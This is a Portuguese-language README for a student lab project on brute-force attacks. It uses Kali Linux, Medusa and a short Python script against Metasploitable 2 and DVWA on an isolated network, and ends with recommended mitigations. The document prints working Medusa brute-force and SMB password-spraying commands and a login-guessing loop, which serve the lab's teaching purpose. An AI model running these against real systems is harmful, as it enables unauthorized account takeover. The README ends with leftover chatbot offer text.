# ciberseguran-a
🛡️ Projeto Prático: Ataques de Força Bruta com Kali Linux + Medusa

Auditoria de Segurança em Ambiente Controlado (Metasploitable 2 e DVWA)

Este projeto foi desenvolvido como parte do desafio da DIO, com o objetivo de praticar técnicas de auditoria de segurança utilizando o Kali Linux, a ferramenta Medusa, ambientes vulneráveis como Metasploitable 2 e DVWA, e boas práticas de documentação e mitigação.

⚠️ Todos os testes foram executados em ambiente controlado e educativo. Nenhuma ação foi realizada fora do laboratório local.

📌 Sumário

Objetivo Geral

Arquitetura do Ambiente

Ferramentas Utilizadas

Configuração do Laboratório

Testes de Ataque

FTP (Medusa)

DVWA Form Brute Force

SMB + Password Spraying

Resultados e Prints

Mitigações Recomendadas

Reflexões e Aprendizados

Como Executar

🎯 Objetivo Geral

Demonstrar a compreensão de técnicas de força bruta contra diferentes serviços, configurar um ambiente vulnerável para testes, documentar os processos técnicos e propor medidas de prevenção.

🖥️ Arquitetura do Ambiente
📌 VirtualBox – 2 Máquinas Virtuais
VM	Sistema	Função	IP
Kali Linux	Kali 2024.x	Atacante	192.168.56.10
Metasploitable 2	Ubuntu vuln	Alvo (FTP/SMB/Web)	192.168.56.12
DVWA	Dentro do Metasploitable ou VM separada	Web vulnerável	192.168.56.12/dvwa

Rede configurada como Host-Only.

🔧 Ferramentas Utilizadas

Kali Linux

Medusa (bruteforce modular)

Nmap (enumeração)

Wordlists personalizadas

DVWA (Damn Vulnerable Web Application)

Metasploitable 2

Git / GitHub

⚙️ Configuração do Laboratório
1️⃣ Ativar rede host-only no VirtualBox

Configurações → Rede → Adaptador 1 → Host-only

Mesma rede para ambas as VMs.

2️⃣ Instalar Medusa (caso não venha no Kali)
sudo apt update
sudo apt install medusa -y

3️⃣ Verificar serviços no Metasploitable
nmap -sV 192.168.56.12

🚀 Testes de Ataque
🟦 1. Força Bruta em FTP (Metasploitable 2)
Wordlist simples

Crie users.txt:

admin
msfadmin
test


Crie passwords.txt:

admin
123
msfadmin

Comando Medusa
medusa -h 192.168.56.12 -u msfadmin -P passwords.txt -M ftp

Resultado esperado:

✔️ Login encontrado
✔️ Acesso FTP validado

🟨 2. Ataque a Formulário Web – DVWA (bruteforce)
Configurar DVWA em Security Level: Low
Identificar campos:

Campo usuário: username

Campo senha: password

Endpoint: /dvwa/vulnerabilities/brute/

Script simples (Python):
import requests

url = "http://192.168.56.12/dvwa/vulnerabilities/brute/"
data = {"username":"admin", "password":"admin", "Login":"Login"}

while senha := input("Senha: "):
    data["password"] = senha
    r = requests.post(url, data=data)
    if "Welcome" in r.text:
        print("Senha encontrada:", senha)
        break

🟩 3. Password Spraying em SMB
Enumeração de usuários:
enum4linux 192.168.56.12


Salvar usuários em users.txt.

Executar password spraying:
medusa -h 192.168.56.12 -U users.txt -p 123456 -M smbnt

📸 Resultados e Prints

Crie uma pasta /images com prints como:

Nmap mostrando portas abertas

Medusa encontrando credenciais

Tela de login do DVWA

SMB enumerating users

Pasta de wordlists

🛡️ Mitigações Recomendadas

✔️ Bloqueio de IP após tentativas consecutivas

✔️ Habilitar 2FA e senhas fortes

✔️ Limitar tentativas de login

✔️ Desativar serviços não utilizados (FTP/SMB)

✔️ Utilizar fail2ban

✔️ Monitoramento de logs

📘 Reflexões e Aprendizados

Entendi como força bruta funciona e por que senhas fracas são perigosas.

Aprendi a configurar um laboratório isolado e ético.

Usei Medusa na prática e aprimorei wordlists.

Explorei ataque web e password spraying.

Documentei tudo em Markdown para portfólio técnico.

▶️ Como Executar

Clone o repositório:

git clone https://github.com/seu-usuario/seu-repo


Acesse as pastas:

/wordlists

/images

/scripts

Siga o README e replique os testes.

Quer que eu gere o README pronto, em arquivo Markdown?

Posso criar agora:

✔ Arquivo completo
✔ Com estrutura, comandos e prints sugeridos
✔ Totalmente personalizado com seu nome, GitHub e prints

É só dizer: “Gerar README.md” ou “Criar o repositório no canvas”.
